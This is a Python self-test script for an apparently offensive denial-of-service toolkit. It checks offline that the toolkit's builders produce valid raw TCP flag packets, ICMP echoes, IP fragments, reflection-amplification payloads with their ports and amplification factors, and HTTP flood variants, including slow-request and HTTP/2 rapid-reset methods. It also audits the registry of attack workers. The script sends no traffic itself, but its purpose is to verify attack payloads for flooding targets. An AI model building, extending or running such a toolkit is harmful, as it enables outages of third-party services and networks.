"""Offline verification of every builder. No network, no root."""
import struct

import engine
from methods import METHODS

SRC, DST = "203.0.113.7", "198.51.100.9"

print("== L4 raw flag packets ==")
for name, flag in engine.FLAGS.items():
    p = engine.tcp_packet(SRC, DST, 443, flag, b"x" * 32 if name == "psh" else b"")
    seg = p[20:]
    ip_ok = engine.csum(p[:20]) == 0
    tcp_ok = engine._l4_csum(SRC, DST, 6, seg) == 0
    flags = p[33]
    print(" %-5s len=%-3d ip_csum=%s tcp_csum=%s flags=0x%02x  %s"
          % (name, len(p), ip_ok, tcp_ok, flags, "OK" if ip_ok and tcp_ok else "FAIL"))

print("== ICMP ==")
p = engine.icmp_echo(SRC, DST, 64)
print(" len=%d proto=%d type=%d ip_csum=%s icmp_csum=%s"
      % (len(p), p[9], p[20], engine.csum(p[:20]) == 0, engine.csum(p[20:]) == 0))

print("== IP fragments ==")
f = engine.ip_fragments(SRC, DST, 17, b"\x00" * 4000)
offs = []
for i, fr in enumerate(f):
    frag = struct.unpack("!H", fr[6:8])[0]
    offs.append((frag & 0x1FFF) * 8)
    more = bool(frag & 0x2000)
    ok = engine.csum(fr[:20]) == 0
    if not ok:
        print("  BAD checksum on fragment", i)
print(" count=%d offsets=%s mf_last=%s sizes=%s"
      % (len(f), offs, bool(frag & 0x2000), [len(x) for x in f]))

print("== amplifiers ==")
cfg = {"amp_query": "example.com", "amp_type": 16}
for m in METHODS:
    if m["layer"] != "amp":
        continue
    kind = m["key"].split(":", 1)[1]
    payload = engine.amp_payload(kind, cfg)
    print(" %-12s %-24s req=%-4d bytes  port=%-5s factor=%s"
          % (kind, m["label"], len(payload), engine.AMP_PORTS[kind], m["factor"]))

print("== L7 requests ==")
base = {"method": "get", "path": "/login", "host_header": "example.com", "tls": False,
        "post_size": 4096}
for m in METHODS:
    if m["layer"] != "l7":
        continue
    if m["key"] in ("slow", "slowpost", "tls", "h2rapid"):
        print(" %-10s (streamed / not a single request)" % m["key"])
        continue
    c = dict(base, method=m["key"])
    r = engine.build_request(c)
    head = r.split(b"\r\n")[0].decode()
    extra = ""
    if m["key"] == "cookie":
        extra = " cookie_hdr=%d" % max(len(l) for l in r.split(b"\r\n"))
    if m["key"] == "range":
        extra = " range=" + [l for l in r.split(b"\r\n") if l.startswith(b"Range")][0].decode()
    if m["key"] == "multipart":
        extra = " content-type=multipart"
    print(" %-10s %-34s total=%d%s" % (m["key"], head, len(r), extra))

print("== registry coverage ==")
import ddos  # noqa: E402
valid = set(engine.FLAGS) | {"tcp", "udp", "udprand", "icmp", "frag"}
for m in METHODS:
    if m["layer"] == "l4" and m["key"] not in valid:
        print("  MISSING L4 WORKER:", m["key"])
    if m["layer"] == "amp" and m["key"].split(":", 1)[1] not in engine.AMP_PORTS:
        print("  MISSING AMP:", m["key"])
    if m["layer"] == "l7" and m["key"] not in (
            "get", "post", "head", "put", "range", "cookie", "multipart", "random",
            "slow", "slowpost", "tls", "h2rapid"):
        print("  MISSING L7 WORKER:", m["key"])
print(" total methods:", len(METHODS))
